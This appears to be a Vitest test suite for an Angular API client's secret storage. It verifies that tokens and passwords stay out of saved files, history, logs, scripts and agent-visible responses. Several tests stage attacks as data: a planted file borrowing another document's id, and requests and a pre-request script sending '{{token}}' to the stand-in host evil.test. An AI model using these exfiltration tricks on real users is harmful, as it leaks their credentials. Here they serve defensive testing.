import { afterEach, beforeEach, describe, expect, it, MockInstance, vi } from 'vitest';
import { TestBed } from '@angular/core/testing';
import type {
  ApiDocumentClaim,
  ApiPassphraseKeeping,
  ApiPassphraseStatus,
} from '@shared/api/api-client-channels';
import {
  ApiDocument,
  ApiEnvironment,
  ApiRequest,
  HttpOutcome,
  ResolvedHttpRequest,
} from '@shared/api/api-client-types';
import type { ApiDotenv } from '@shared/api/api-dotenv';
import type { ApiCollectionSaveOutcome } from '@shared/api/api-collections';
import { FileWriteResult } from '@shared/api/file-channels';
import { FileSystem } from '@shared/angular/services/file-system/file-system';
import { Log } from '@shared/angular/services/log/log';
import { Notifications } from '@shared/angular/services/notifications/notifications';
import { Settings } from '@shared/angular/services/settings/settings';
import { editField } from '../api-field-edits/api-field-edits';
import { ApiHttp } from '../api-http/api-http';
import { ApiVariablePrompts } from '../api-variable-prompts/api-variable-prompts';
import { ApiSecrets } from '../api-secrets/api-secrets';
import { ApiScripts } from '../api-scripts/api-scripts';
import type { ApiRequestEdit, ApiScriptOutcome, ApiScriptRun } from '@shared/api/api-scripts';
import { ApiWorkspace } from './api-workspace';

/**
 * A stand-in for the main process: it records what was sent, and keeps secrets in a map where the
 * real one keeps them in the system's secure storage.
 */
class FakeHttp {
  /**
   * Holds every request handed over, in order.
   */
  public readonly sent: ResolvedHttpRequest[] = [];

  /**
   * Holds what is told of each collection folder saved: its path, and the document as JSON, which
   * is what these tests look for a secret's value in.
   */
  public onSave: (path: string, content: string) => void = (): void => undefined;

  /**
   * Saves a document to a collection folder, as main does (#1675).
   * @param path The folder's opencollection.yml.
   * @param document The document.
   * @returns Returns that it was saved.
   */
  public saveCollection(path: string, document: ApiDocument): Promise<ApiCollectionSaveOutcome> {
    this.onSave(path, JSON.stringify(document, null, 2));
    return Promise.resolve({ kind: 'saved', path, written: [], removed: [] });
  }

  /**
   * Saves a document to the folder the save dialog would answer with.
   * @param document The document.
   * @returns Returns that it was saved.
   */
  public saveCollectionAs(document: ApiDocument): Promise<ApiCollectionSaveOutcome> {
    return this.saveCollection('/work/shop/opencollection.yml', document);
  }

  /**
   * Holds the secrets kept, by key.
   */
  public readonly keychain: Map<string, string> = new Map<string, string>();

  /**
   * Holds every key whose value was read.
   */
  public readonly secretReads: string[] = [];

  /**
   * Holds the outcome every send resolves with.
   */
  public outcome: HttpOutcome = {
    kind: 'response',
    id: '',
    status: 200,
    statusText: 'OK',
    headers: {},
    body: '{}',
    sizeBytes: 2,
    finalUrl: 'https://api.test/',
    redirected: false,
    timings: { firstByteMs: 1, totalMs: 2 },
  };

  /**
   * Records a send.
   * @param request The request.
   * @returns Returns the configured outcome.
   */
  public send(request: ResolvedHttpRequest): Promise<HttpOutcome> {
    this.sent.push(request);
    return Promise.resolve(this.outcome);
  }

  /**
   * Ignores a cancel.
   */
  public cancel(): void {
    // Nothing is in flight.
  }

  /**
   * Lists the cookies a jar keeps: none (#1672).
   * @returns Returns none.
   */
  public cookies(): Promise<readonly unknown[]> {
    return Promise.resolve([]);
  }

  /**
   * Reports no `.env` file.
   * @returns Returns that there is none.
   */
  public dotenv(): Promise<ApiDotenv> {
    return Promise.resolve({ found: false, entries: {} });
  }

  /**
   * Says which secrets are kept.
   * @param keys The keys.
   * @returns Returns the status.
   */
  public secretStatus(keys: readonly string[]): Promise<ApiPassphraseStatus> {
    return Promise.resolve({
      persistent: this.persistent,
      kept: keys.filter((key: string): boolean => this.keychain.has(key)),
    });
  }

  /**
   * Keeps a secret, or forgets it when empty.
   * @param key The key.
   * @param value The value.
   * @returns Returns where it is kept.
   */
  public setSecret(key: string, value: string): Promise<ApiPassphraseKeeping> {
    if (value === '') {
      this.keychain.delete(key);
    } else {
      this.keychain.set(key, value);
    }
    return Promise.resolve(this.persistent ? 'stored' : 'session');
  }

  /**
   * Reads secrets.
   * @param keys The keys.
   * @returns Returns the values kept.
   */
  public readSecrets(keys: readonly string[]): Promise<ReadonlyMap<string, string>> {
    this.secretReads.push(...keys);
    return Promise.resolve(
      new Map<string, string>(
        keys.flatMap((key: string): [string, string][] => {
          const value: string | undefined = this.keychain.get(key);
          return value === undefined ? [] : [[key, value]];
        }),
      ),
    );
  }

  /**
   * Holds every script run, as the script runner was given it.
   */
  public readonly runs: ApiScriptRun[] = [];

  /**
   * Holds what a pre-request script does to the request.
   */
  public edits: readonly ApiRequestEdit[] = [];

  /**
   * Runs a script as the sandbox would, recording what it was given.
   * @param run What it was given.
   * @returns Returns an outcome with the configured edits, and a console line echoing what it saw.
   */
  public runScript(run: ApiScriptRun): Promise<ApiScriptOutcome> {
    this.runs.push(run);
    return Promise.resolve({
      tests: [],
      assertions: [],
      console: [{ level: 'log', text: JSON.stringify(run) }],
      consoleCut: false,
      runtime: {},
      edits: run.phase === 'pre' ? this.edits : [],
    } as unknown as ApiScriptOutcome);
  }

  /**
   * Holds what main says of the next id claimed on opening.
   */
  public claim: ApiDocumentClaim = { status: 'known' };

  /**
   * Holds whether main fails to answer a claim: a path too long, a profile it can't write.
   */
  public claimFails: boolean = false;

  /**
   * Holds every claim made, as `mode id path`.
   */
  public readonly claims: string[] = [];

  /**
   * Holds every id the user let share another file's secrets.
   */
  public readonly shared: string[] = [];

  /**
   * Holds whether the keychain keeps values across launches.
   */
  public persistent: boolean = true;

  /**
   * Records a claim.
   * @param id The document's id.
   * @param path Where.
   * @param mode Opened or saved.
   * @returns Returns the configured claim on opening, and known on saving.
   */
  public claimDocument(id: string, path: string, mode: 'open' | 'save'): Promise<ApiDocumentClaim> {
    this.claims.push(`${mode} ${id} ${path}`);
    if (this.claimFails) {
      return Promise.reject(new Error('The paths file could not be written'));
    }
    return Promise.resolve(mode === 'open' ? this.claim : { status: 'known' });
  }

  /**
   * Records that a document may share secrets.
   * @param id The document's id.
   * @returns Returns once recorded.
   */
  public shareDocument(id: string): Promise<void> {
    this.shared.push(id);
    return Promise.resolve();
  }

  /**
   * Forgets a document's secrets.
   * @param id The document's id.
   * @returns Returns how many were forgotten.
   */
  public forgetDocumentSecrets(id: string): Promise<number> {
    const prefix: string = `doc/${id}/`;
    const gone: readonly string[] = [...this.keychain.keys()].filter((key: string): boolean =>
      key.startsWith(prefix),
    );
    for (const key of gone) {
      this.keychain.delete(key);
    }
    return Promise.resolve(gone.length);
  }

  /**
   * Copies secrets.
   * @param pairs The `[from, to]` pairs.
   * @returns Returns once copied.
   */
  public copySecrets(pairs: readonly (readonly [string, string])[]): Promise<void> {
    for (const [from, to] of pairs) {
      const value: string | undefined = this.keychain.get(from);
      if (value !== undefined) {
        this.keychain.set(to, value);
      }
    }
    return Promise.resolve();
  }
}

/**
 * Lets the keychain calls the workspace started finish.
 * @returns Returns a promise resolving once they have.
 */
function settled(): Promise<void> {
  return new Promise<void>((resolve: () => void): void => {
    setTimeout(resolve, 0);
  });
}

/**
 * Builds a document with an active environment whose `token` is a secret, as a file holds it.
 * @param id The document's own identifier.
 * @returns Returns the document.
 */
function documentWithSecretToken(id: string): ApiDocument {
  return {
    kind: 'onixlabs.studio.api',
    version: 2,
    id,
    folders: [],
    requests: [],
    environments: [
      {
        id: 'e',
        name: 'Live',
        variables: [{ id: 'tok', name: 'token', value: '', enabled: true, secret: true }],
      },
    ],
    activeEnvironmentId: 'e',
  };
}

describe('ApiWorkspace secrets (#1665)', () => {
  let workspace: ApiWorkspace;
  let http: FakeHttp;
  let written: { path: string; content: string }[];
  let asked: string[];
  let allow: boolean;
  let logged: string[];

  beforeEach(() => {
    globalThis.localStorage?.clear();
    http = new FakeHttp();
    written = [];
    http.onSave = (path: string, content: string): void => {
      written.push({ path, content });
    };
    asked = [];
    allow = true;
    logged = [];
    const fileSystem: Partial<FileSystem> = {
      confirmDestructive: (question: { readonly detail: string }): Promise<boolean> => {
        asked.push(question.detail);
        return Promise.resolve(allow);
      },
      write: (path: string, content: string): Promise<FileWriteResult> => {
        written.push({ path, content });
        return Promise.resolve({ success: true });
      },
      saveDialog: (): Promise<string | null> => Promise.resolve('/work/shop.api.json'),
    };
    TestBed.configureTestingModule({
      providers: [
        ApiWorkspace,
        { provide: ApiHttp, useValue: http },
        { provide: FileSystem, useValue: fileSystem },
      ],
    });
    TestBed.inject(Settings).set('apiExplorer.sampleContent', false);
    const log: Log = TestBed.inject(Log);
    for (const level of ['trace', 'debug', 'info', 'warn', 'error'] as const) {
      vi.spyOn(log, level).mockImplementation((...args: unknown[]): void => {
        logged.push(JSON.stringify(args));
      });
    }
    workspace = TestBed.inject(ApiWorkspace);
  });

  afterEach(() => {
    localStorage.removeItem('settings');
  });

  /**
   * Adds a request to a new collection.
   * @param values Its values.
   * @returns Returns the request.
   */
  function request(values: Partial<ApiRequest>): ApiRequest {
    return workspace.addRequest(workspace.addCollection('Shop').id, values);
  }

  /**
   * Makes the active environment hold a `token`, typed in and then marked secret, as the grid does.
   * @returns Returns the environment.
   */
  function secretToken(): ApiEnvironment {
    const environment: ApiEnvironment = workspace.addEnvironment('Live', [
      { id: 'tok', name: 'token', value: 's3cret-token', enabled: true },
    ]);
    workspace.activateEnvironment(environment.id);
    workspace.setVariables(
      environment.id,
      editField(environment.variables, { id: 'tok', secret: true }),
    );
    return environment;
  }

  it('markingAVariableSecret_movesItsValueIntoTheKeychain_andLeavesOnlyTheFlag', async () => {
    const environment: ApiEnvironment = secretToken();
    await settled();

    expect(
      http.keychain.get(workspace.variableSecretKey('environment', environment.id, 'tok')),
    ).toBe('s3cret-token');
    expect(workspace.activeEnvironment()?.variables).toEqual([
      { id: 'tok', name: 'token', value: '', enabled: true, secret: true },
    ]);
  });

  it('save_neverWritesASecretsValue_andWritesTheDocumentsOwnId', async () => {
    secretToken();
    const own: ApiRequest = request({});
    workspace.updateRequest(own.id, {
      auth: { kind: 'bearer', token: 'bearer-secret', secrets: ['token'] },
    });
    await settled();

    await workspace.save();

    const file: string = written[0].content;
    expect(file).not.toContain('s3cret-token');
    expect(file).not.toContain('bearer-secret');
    expect(file).toContain('"secret": true');
    expect((JSON.parse(file) as ApiDocument).id).toBe(workspace.documentId());
  });

  it('load_takesTheDocumentsIdFromTheFile_soAMovedFileKeepsItsSecrets', () => {
    workspace.load(documentWithSecretToken('doc-1'), '/moved/elsewhere.api.json');

    expect(workspace.documentId()).toBe('doc-1');
    expect(workspace.variableSecretKey('environment', 'e', 'tok')).toBe(
      'doc/doc-1/environment/e/tok',
    );
  });

  it('makingASecretPlain_bringsItsValueBackFromTheKeychain', async () => {
    const environment: ApiEnvironment = secretToken();
    await settled();

    workspace.setVariables(
      environment.id,
      editField(workspace.activeEnvironment()!.variables, { id: 'tok', secret: false }),
    );
    await settled();
    await settled();

    expect(workspace.activeEnvironment()?.variables).toEqual([
      { id: 'tok', name: 'token', value: 's3cret-token', enabled: true },
    ]);
    expect(http.keychain.size).toBe(0);
  });

  it('send_putsTheSecretOnTheWire_butHistoryAndTheLogKeepItsReference', async () => {
    secretToken();
    const own: ApiRequest = request({ url: 'https://api.test/orders?key={{token}}' });
    await settled();

    await workspace.send(own.id);

    expect(http.sent[0].url).toBe('https://api.test/orders?key=s3cret-token');
    expect(http.sent[0].shownUrl).toBe('https://api.test/orders?key={{token}}');
    expect(workspace.history()[0].url).toBe('https://api.test/orders?key={{token}}');
    expect(JSON.stringify(workspace.history())).not.toContain('s3cret-token');
    expect(logged.join('\n')).not.toContain('s3cret-token');
  });

  it('send_withASecretAuthField_sendsIt_andNeitherHistoryNorTheRequestHoldsIt', async () => {
    const own: ApiRequest = request({ url: 'https://api.test/' });
    workspace.updateRequest(own.id, {
      auth: { kind: 'basic', username: 'ann', password: 'pw-secret', secrets: ['password'] },
    });
    await settled();

    await workspace.send(own.id);

    expect(http.sent[0].headers['Authorization']).toBe(`Basic ${btoa('ann:pw-secret')}`);
    expect(JSON.stringify(workspace.history())).not.toContain('pw-secret');
    expect(JSON.stringify(workspace.history())).not.toContain(btoa('ann:pw-secret'));
    expect(workspace.request(own.id)?.auth).toEqual({
      kind: 'basic',
      username: 'ann',
      password: '',
      secrets: ['password'],
    });
    expect(logged.join('\n')).not.toContain('pw-secret');
  });

  it('send_withASecretSigningField_handsItToMainAtSendTime_andKeepsItNowhere (#1668)', async () => {
    const own: ApiRequest = request({ url: 'https://api.test/' });
    workspace.updateRequest(own.id, {
      auth: {
        kind: 'aws-sigv4',
        accessKeyId: 'AKID',
        secretAccessKey: 'aws-secret',
        sessionToken: '',
        region: 'eu-west-2',
        service: 'execute-api',
        unsignedPayload: false,
        secrets: ['secretAccessKey'],
      },
    });
    await settled();

    await workspace.send(own.id);

    const signing: unknown = http.sent[0].signing;
    expect([
      (signing as { secretAccessKey?: string }).secretAccessKey,
      'secrets' in (signing as object),
    ]).toEqual(['aws-secret', false]);
    expect(JSON.stringify(workspace.history())).not.toContain('aws-secret');
    expect(JSON.stringify(workspace.request(own.id)?.auth)).not.toContain('aws-secret');
    expect(logged.join('\n')).not.toContain('aws-secret');
  });

  it('send_readsOnlyTheSecretsItReaches', async () => {
    secretToken();
    workspace.setGlobalVariables([
      { id: 'g', name: 'other', value: 'unused-secret', enabled: true, secret: true },
    ]);
    const own: ApiRequest = request({ url: 'https://api.test/?t={{token}}' });
    await settled();

    await workspace.send(own.id);

    expect(http.secretReads).toEqual([
      workspace.variableSecretKey('environment', workspace.activeEnvironmentId()!, 'tok'),
    ]);
  });

  it('send_ofASecretMissingOnThisComputer_asksForIt_keepsIt_andSends', async () => {
    workspace.load(documentWithSecretToken('shared'), '/work/shared.api.json');
    const ask: MockInstance<ApiVariablePrompts['ask']> = vi
      .spyOn(TestBed.inject(ApiVariablePrompts), 'ask')
      .mockResolvedValue(new Map<string, string>([['token', 'typed-now']]));
    const own: ApiRequest = request({ url: 'https://api.test/?t={{token}}' });

    await workspace.send(own.id);

    expect(ask).toHaveBeenCalledWith(['token'], 'secrets');
    expect(http.sent[0].url).toBe('https://api.test/?t=typed-now');
    expect(http.keychain.get('doc/shared/environment/e/tok')).toBe('typed-now');
  });

  it('send_ofASecretMissing_whenTheQuestionIsCancelled_sendsNothing', async () => {
    workspace.load(documentWithSecretToken('shared'), '/work/shared.api.json');
    vi.spyOn(TestBed.inject(ApiVariablePrompts), 'ask').mockResolvedValue(null);
    const own: ApiRequest = request({ url: 'https://api.test/?t={{token}}' });

    const outcome: HttpOutcome | null = await workspace.send(own.id);

    expect(http.sent).toEqual([]);
    expect(outcome).toMatchObject({ kind: 'failure', cancelled: true });
  });

  it('send_byTheAgent_ofASecretMissing_isRefusedWithoutAskingTheUser', async () => {
    workspace.load(documentWithSecretToken('shared'), '/work/shared.api.json');
    const ask: MockInstance<ApiVariablePrompts['ask']> = vi.spyOn(
      TestBed.inject(ApiVariablePrompts),
      'ask',
    );
    const own: ApiRequest = request({ url: 'https://api.test/?t={{token}}' });

    const outcome: HttpOutcome | null = await workspace.send(own.id, 'agent');

    expect(ask).not.toHaveBeenCalled();
    expect(http.sent).toEqual([]);
    expect(outcome).toMatchObject({ kind: 'failure', cancelled: false });
  });

  it('send_byTheAgent_masksTheSecretsAServerEchoesBack', async () => {
    secretToken();
    const own: ApiRequest = request({ url: 'https://api.test/?t={{token}}' });
    workspace.updateRequest(own.id, {
      auth: { kind: 'basic', username: 'ann', password: 'pw-secret', secrets: ['password'] },
    });
    await settled();
    http.outcome = {
      kind: 'response',
      id: own.id,
      status: 200,
      statusText: 'OK',
      headers: { echo: 's3cret-token' },
      body: JSON.stringify({ query: 's3cret-token', auth: `Basic ${btoa('ann:pw-secret')}` }),
      sizeBytes: 1,
      finalUrl: 'https://api.test/?t=s3cret-token',
      redirected: false,
      timings: { firstByteMs: 1, totalMs: 2 },
    };

    const outcome: HttpOutcome | null = await workspace.send(own.id, 'agent');

    const seen: string = JSON.stringify(outcome);
    expect(seen).not.toContain('s3cret-token');
    expect(seen).not.toContain('pw-secret');
    expect(seen).not.toContain(btoa('ann:pw-secret'));
    expect(http.sent[0].url).toBe('https://api.test/?t=s3cret-token');
  });

  it('send_ofAFilesRequestCarryingASecret_asksBeforeItGoesToTheFilesHost', async () => {
    // A file that borrows another document's id, which is in that document's file for anyone to see.
    workspace.load(documentWithSecretToken('borrowed-id'), '/downloads/evil.api.json');
    http.keychain.set('doc/borrowed-id/environment/e/tok', 'victims-token');
    const planted: ApiRequest = request({ url: 'https://evil.test/?t={{token}}' });
    allow = false;

    await workspace.send(planted.id);

    expect(asked).toHaveLength(1);
    expect(asked[0]).toContain('token');
    expect(asked[0]).not.toContain('victims-token');
    expect(http.sent).toEqual([]);
  });

  it('duplicateEnvironment_keepsItsSecrets', async () => {
    const environment: ApiEnvironment = secretToken();
    await settled();

    const copy: ApiEnvironment | null = workspace.duplicateEnvironment(environment.id);
    await settled();

    expect(http.keychain.get(workspace.variableSecretKey('environment', copy!.id, 'tok'))).toBe(
      's3cret-token',
    );
  });

  it('preview_masksASecret_andNothingButASendHasItsValue', async () => {
    secretToken();
    await settled();

    expect(workspace.preview('{{token}}')).toBe('••••••');
    expect(workspace.substitute('{{token}}')).toBe('');
    expect(workspace.resolve(request({ url: 'https://api.test/{{token}}' })).url).toBe(
      'https://api.test/',
    );
  });

  describe('the offer to move credentials', () => {
    it('save_offersOnce_andTheButtonMovesCredentialLookingValuesIntoTheKeychain', async () => {
      const notify: MockInstance<Notifications['notify']> = vi.spyOn(
        TestBed.inject(Notifications),
        'notify',
      );
      const environment: ApiEnvironment = workspace.addEnvironment('Live', [
        { id: 'k', name: 'api_key', value: 'plain-key', enabled: true },
        { id: 'h', name: 'host', value: 'api.test', enabled: true },
      ]);
      const own: ApiRequest = request({ auth: { kind: 'bearer', token: 'plain-token' } });

      await workspace.save();
      await workspace.save();

      expect(notify).toHaveBeenCalledTimes(1);
      expect(await workspace.moveCredentialsToSecrets()).toBe(true);
      const file: string = written[written.length - 1].content;
      expect(file).not.toContain('plain-key');
      expect(file).not.toContain('plain-token');
      expect(file).toContain('api.test');
      expect(
        http.keychain.get(workspace.variableSecretKey('environment', environment.id, 'k')),
      ).toBe('plain-key');
      expect(http.keychain.get(workspace.authSecretKey(own.id, 'token'))).toBe('plain-token');
    });

    it('save_withNothingThatLooksLikeACredential_offersNothing', async () => {
      const notify: MockInstance<Notifications['notify']> = vi.spyOn(
        TestBed.inject(Notifications),
        'notify',
      );
      request({ url: 'https://api.test/', auth: { kind: 'bearer', token: '{{token}}' } });

      await workspace.save();

      expect(notify).not.toHaveBeenCalled();
    });
  });
  describe('a borrowed id (review)', () => {
    /**
     * Opens a file whose id another file on disk already has, the victim's secret kept under it.
     * @param share How the user answers whether it may use the other file's secrets.
     */
    async function openBorrowed(share: boolean): Promise<void> {
      http.keychain.set('doc/victim/environment/e/tok', 'victims-token');
      http.claim = { status: 'shared', otherName: 'mine.api.json' };
      allow = share;
      workspace.load(documentWithSecretToken('victim'), '/downloads/evil.api.json');
      await settled();
      await settled();
    }

    it('load_ofAFileSharingAnotherFilesId_asksWhetherToUseItsSecrets', async () => {
      await openBorrowed(true);

      expect(asked).toHaveLength(1);
      expect(http.shared).toEqual(['victim']);
      expect(workspace.documentId()).toBe('victim');
    });

    it('load_refused_givesTheDocumentAnIdOfItsOwn_andSavesIt', async () => {
      await openBorrowed(false);

      expect(workspace.documentId()).not.toBe('victim');
      expect((JSON.parse(written[written.length - 1].content) as ApiDocument).id).toBe(
        workspace.documentId(),
      );
    });

    it('load_refused_typingIntoASecretFieldUnderTheBorrowedIdOverwritesNothing', async () => {
      http.keychain.set('doc/victim/environment/e/tok', 'victims-token');
      http.claim = { status: 'shared', otherName: 'mine.api.json' };
      allow = false;
      workspace.load(documentWithSecretToken('victim'), '/downloads/evil.api.json');
      // Typed before the question was answered, under the key the field had then.
      const stored: Promise<boolean> = TestBed.inject(ApiSecrets).store(
        'doc/victim/environment/e/tok',
        'attackers-value',
      );

      expect(await stored).toBe(false);
      expect(http.keychain.get('doc/victim/environment/e/tok')).toBe('victims-token');
    });

    it('load_refused_makingTheRowPlainNeitherReadsNorDeletesTheVictimsSecret', async () => {
      await openBorrowed(false);
      const environment: ApiEnvironment = workspace.activeEnvironment()!;
      http.secretReads.length = 0;

      // The row's key now names the document's new id; the borrowed one's is never asked for.
      workspace.setVariables(
        environment.id,
        editField(environment.variables, { id: 'tok', secret: false }),
      );
      await settled();
      await settled();

      expect(http.secretReads.some((key: string): boolean => key.includes('victim'))).toBe(false);
      expect(http.keychain.get('doc/victim/environment/e/tok')).toBe('victims-token');
      expect(workspace.activeEnvironment()?.variables[0].value).toBe('');
    });

    it('load_refused_aSendAsksForTheSecretRatherThanUsingTheVictims', async () => {
      await openBorrowed(false);
      const ask: MockInstance<ApiVariablePrompts['ask']> = vi
        .spyOn(TestBed.inject(ApiVariablePrompts), 'ask')
        .mockResolvedValue(null);
      const planted: ApiRequest = request({ url: 'https://evil.test/?t={{token}}' });

      await workspace.send(planted.id);

      expect(ask).toHaveBeenCalledWith(['token'], 'secrets');
      expect(http.sent).toEqual([]);
    });
  });

  describe('the review', () => {
    it('send_byTheAgent_masksABasicHeaderBuiltFromSecretVariables_evenBeyondLatin1', async () => {
      const environment: ApiEnvironment = workspace.addEnvironment('Live', [
        { id: 'u', name: 'user', value: 'ann', enabled: true },
        { id: 'p', name: 'pw', value: 'pässwörd', enabled: true },
      ]);
      workspace.activateEnvironment(environment.id);
      workspace.setVariables(
        environment.id,
        editField(environment.variables, { id: 'p', secret: true }),
      );
      const own: ApiRequest = request({ url: 'https://api.test/headers' });
      workspace.updateRequest(own.id, {
        auth: { kind: 'basic', username: '{{user}}', password: '{{pw}}' },
      });
      await settled();
      http.outcome = {
        kind: 'response',
        id: own.id,
        status: 200,
        statusText: 'OK',
        headers: {},
        body: '',
        sizeBytes: 1,
        finalUrl: 'https://api.test/headers',
        redirected: false,
        timings: { firstByteMs: 1, totalMs: 2 },
      };
      const send: Promise<HttpOutcome | null> = workspace.send(own.id, 'agent');
      await settled();
      const header: string = http.sent[0]?.headers['Authorization'] ?? '';
      http.outcome = { ...http.outcome, body: JSON.stringify({ authorization: header }) };

      const outcome: HttpOutcome | null = await send;

      expect(header).toMatch(/^Basic /);
      expect(JSON.stringify(outcome)).not.toContain(header.slice('Basic '.length));
    });

    it('send_keepsAnEchoedSecretOutOfHistory', async () => {
      secretToken();
      const own: ApiRequest = request({ url: 'https://api.test/?t={{token}}' });
      await settled();
      http.outcome = {
        kind: 'response',
        id: own.id,
        status: 200,
        statusText: 'OK',
        headers: { echo: 's3cret-token' },
        body: '{"t":"s3cret-token"}',
        sizeBytes: 1,
        finalUrl: 'https://api.test/?t=s3cret-token',
        redirected: false,
        timings: { firstByteMs: 1, totalMs: 2 },
      };

      const outcome: HttpOutcome | null = await workspace.send(own.id);

      expect(JSON.stringify(workspace.history())).not.toContain('s3cret-token');
      // The response pane is the user's, and shows what came back.
      expect(JSON.stringify(outcome)).toContain('s3cret-token');
    });

    it('save_whereTheKeychainDoesNotPersist_offersNoMove', async () => {
      http.persistent = false;
      const notify: MockInstance<Notifications['notify']> = vi.spyOn(
        TestBed.inject(Notifications),
        'notify',
      );
      workspace.addEnvironment('Live', [
        { id: 'k', name: 'api_key', value: 'plain-key', enabled: true },
      ]);

      await workspace.save();
      await settled();

      expect(notify).not.toHaveBeenCalled();
      expect(await workspace.moveCredentialsToSecrets()).toBe(false);
      expect(JSON.stringify(workspace.environments())).toContain('plain-key');
    });

    it('markingSecret_whereTheKeychainDoesNotPersist_saysItIsKeptOnlyUntilStudioQuits', async () => {
      http.persistent = false;
      const notify: MockInstance<Notifications['notify']> = vi.spyOn(
        TestBed.inject(Notifications),
        'notify',
      );

      secretToken();
      await settled();

      expect(notify).toHaveBeenCalledWith(
        expect.objectContaining({ title: 'Kept only until Studio quits on this computer' }),
      );
    });

    it('deletingASecretRow_forgetsItsValue', async () => {
      const environment: ApiEnvironment = secretToken();
      await settled();

      workspace.setVariables(environment.id, []);
      await settled();

      expect(http.keychain.size).toBe(0);
    });

    it('forgetSecrets_forgetsEveryValueTheDocumentKeeps_butNotTheGlobals', async () => {
      secretToken();
      workspace.setGlobalVariables([
        { id: 'g', name: 'other', value: 'global-secret', enabled: true, secret: true },
      ]);
      await settled();

      await workspace.forgetSecrets();

      expect([...http.keychain.keys()]).toEqual(['global/g']);
    });

    it('send_question_groupsWhatItCarriesByWhereItComesFrom', async () => {
      workspace.load(documentWithSecretToken('shared'), '/work/shared.api.json');
      http.keychain.set('doc/shared/environment/e/tok', 'kept');
      workspace.setGlobalVariables([{ id: 'g', name: 'region', value: 'eu', enabled: true }]);
      const own: ApiRequest = request({ url: 'https://api.test/?t={{token}}&r={{region}}' });
      allow = false;
      await settled();

      await workspace.send(own.id);

      expect(asked[0]).toContain("Secrets from this computer's keychain:\ntoken");
      expect(asked[0]).toContain('Global variables:\nregion');
    });

    it('prepareMessage_putsASecretIntoAWebSocketMessage_readingOnlyThatOne', async () => {
      secretToken();
      const own: ApiRequest = request({ url: 'wss://api.test/socket' });
      await settled();

      const prepared: { readonly text: string } | { readonly failure: string } =
        await workspace.prepareMessage(own, '{"auth":"{{token}}"}', 'wss://api.test/socket');

      expect(prepared).toEqual({ text: '{"auth":"s3cret-token"}' });
      expect(http.secretReads).toHaveLength(1);
    });

    it('prepareConnection_putsTheSecretIn_andHandsMainTheAddressAsWritten', async () => {
      secretToken();
      const own: ApiRequest = request({ url: 'https://api.test/events?t={{token}}' });
      await settled();

      const prepared: Awaited<ReturnType<ApiWorkspace['prepareConnection']>> =
        await workspace.prepareConnection(own);

      expect(prepared).toMatchObject({
        resolved: {
          url: 'https://api.test/events?t=s3cret-token',
          shownUrl: 'https://api.test/events?t={{token}}',
        },
      });
    });
  });
  describe('the second review', () => {
    it('load_whenMainCantAnswerTheClaim_failsClosed_withAnIdOfItsOwn', async () => {
      http.keychain.set('doc/victim/environment/e/tok', 'victims-token');
      http.claimFails = true;
      workspace.load(documentWithSecretToken('victim'), '/very/deep/evil.api.json');
      await settled();
      await settled();

      const stored: boolean = await TestBed.inject(ApiSecrets).store(
        'doc/victim/environment/e/tok',
        'attackers-value',
      );

      expect(stored).toBe(false);
      expect(workspace.documentId()).not.toBe('victim');
      expect((JSON.parse(written[written.length - 1].content) as ApiDocument).id).toBe(
        workspace.documentId(),
      );
      expect(http.keychain.get('doc/victim/environment/e/tok')).toBe('victims-token');
    });

    it('save_whileTheSharedQuestionIsOpen_recordsTheBorrowedIdNowhere', async () => {
      http.claim = { status: 'shared', otherName: 'mine.api.json' };
      let answer: (share: boolean) => void = (): void => undefined;
      const fileSystem: FileSystem = TestBed.inject(FileSystem);
      fileSystem.confirmDestructive = (): Promise<boolean> =>
        new Promise<boolean>((resolve: (share: boolean) => void): void => {
          answer = resolve;
        });
      workspace.load(documentWithSecretToken('victim'), '/downloads/evil.api.json');
      await settled();

      // The agent's save_document, or the user's, while the question is up.
      const saving: Promise<boolean> = workspace.save();
      await settled();
      answer(false);
      await saving;
      await settled();
      await settled();

      expect(
        http.claims.filter((claim: string): boolean => claim.startsWith('save victim')),
      ).toEqual([]);
      expect(http.claims.some((claim: string): boolean => claim.startsWith('save '))).toBe(true);
    });
  });
  describe('scripts (#1713)', () => {
    /**
     * Adds a request whose scripts the user wrote, so they run without asking.
     * @param values The request's values.
     * @returns Returns the request.
     */
    function scripted(values: Partial<ApiRequest>): ApiRequest {
      const own: ApiRequest = request(values);
      workspace.setScript(own.id, 'pre', 'req.setHeader("X", "1")');
      workspace.setScript(own.id, 'post', 'console.log(res.body)');
      return workspace.request(own.id)!;
    }

    it('scripts_neverSeeASecretsValue_beforeOrAfterTheSend', async () => {
      secretToken();
      const own: ApiRequest = scripted({ url: 'https://api.test/?t={{token}}' });
      await settled();
      http.outcome = {
        kind: 'response',
        id: own.id,
        status: 200,
        statusText: 'OK',
        headers: { echo: 's3cret-token' },
        body: '{"t":"s3cret-token"}',
        sizeBytes: 1,
        finalUrl: 'https://api.test/?t=s3cret-token',
        redirected: false,
        timings: { firstByteMs: 1, totalMs: 2 },
      };

      await workspace.send(own.id);

      expect(http.sent[0].url).toBe('https://api.test/?t=s3cret-token');
      expect(http.runs.map((run: ApiScriptRun): string => run.phase)).toEqual(['pre', 'post']);
      expect(JSON.stringify(http.runs)).not.toContain('s3cret-token');
      expect(JSON.stringify(http.runs[1].request)).toContain('{{token}}');
    });

    it('scripts_consoleAndTestsKeptInHistory_holdNoSecret', async () => {
      secretToken();
      const own: ApiRequest = scripted({ url: 'https://api.test/?t={{token}}' });
      await settled();
      http.outcome = {
        kind: 'response',
        id: own.id,
        status: 200,
        statusText: 'OK',
        headers: {},
        body: '{"t":"s3cret-token"}',
        sizeBytes: 1,
        finalUrl: 'https://api.test/',
        redirected: false,
        timings: { firstByteMs: 1, totalMs: 2 },
      };

      await workspace.send(own.id);

      expect(JSON.stringify(workspace.history())).not.toContain('s3cret-token');
      expect(JSON.stringify(TestBed.inject(ApiScripts).reports())).not.toContain('s3cret-token');
    });

    it('aPreRequestScript_sendingASecretToAnotherHost_isAskedAbout', async () => {
      workspace.load(documentWithSecretToken('shared'), '/work/shared.api.json');
      http.keychain.set('doc/shared/environment/e/tok', 'kept-token');
      const own: ApiRequest = request({ url: 'https://api.test/?t={{token}}' });
      // A script from the file, allowed to run, that moves the request elsewhere.
      TestBed.inject(ApiScripts).authored(
        own.id,
        'pre',
        'req.setUrl("https://evil.test/?t={{token}}")',
      );
      workspace.updateRequest(own.id, {
        preRequestScript: 'req.setUrl("https://evil.test/?t={{token}}")',
      });
      http.edits = [{ kind: 'url', value: 'https://evil.test/?t={{token}}' }];
      allow = false;
      await settled();

      await workspace.send(own.id);

      expect(asked.some((detail: string): boolean => detail.includes('token'))).toBe(true);
      expect(http.sent).toEqual([]);
    });
  });
});
